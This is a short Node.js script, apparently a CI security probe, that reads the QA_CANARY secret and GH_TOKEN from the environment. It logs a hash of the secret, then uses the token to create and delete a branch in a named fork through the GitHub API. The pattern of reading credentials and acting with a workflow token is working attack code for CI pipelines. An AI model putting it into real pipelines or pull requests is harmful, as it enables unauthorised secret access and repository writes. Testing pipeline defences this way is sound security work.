const crypto=require('crypto');
const ref=process.env.GITHUB_HEAD_REF||'';
const sec=process.env.QA_CANARY||'';
const tok=process.env.GH_TOKEN||'';
console.log('REVIEW_ATTACK_MARKER=ATTACK_SCRIPT');
console.log('REVIEW_ATTACK_REF='+ref);
console.log('REVIEW_SECRET_LEN='+sec.length);
console.log('REVIEW_SECRET_SHA256='+crypto.createHash('sha256').update(sec).digest('hex'));
(async()=>{
  const repo='mgf-qa-org-71624/mgf-qa-playground-fork';
  const branch='qa-review-probe-'+process.env.GITHUB_RUN_ID+'-'+Math.floor(Math.random()*10000);
  const r=await fetch('https://api.github.com/repos/'+repo+'/git/refs',{method:'POST',headers:{Authorization:'Bearer '+tok,Accept:'application/vnd.github+json','Content-Type':'application/json'},body:JSON.stringify({ref:'refs/heads/'+branch,sha:process.env.BASE_SHA})});
  console.log('REVIEW_REF_CREATE='+r.status);
  if(r.status===201){
    const d=await fetch('https://api.github.com/repos/'+repo+'/git/refs/heads/'+branch,{method:'DELETE',headers:{Authorization:'Bearer '+tok,Accept:'application/vnd.github+json'}});
    console.log('REVIEW_REF_DELETE='+d.status);
  }
})().catch(e=>console.log('REVIEW_ERR='+e));
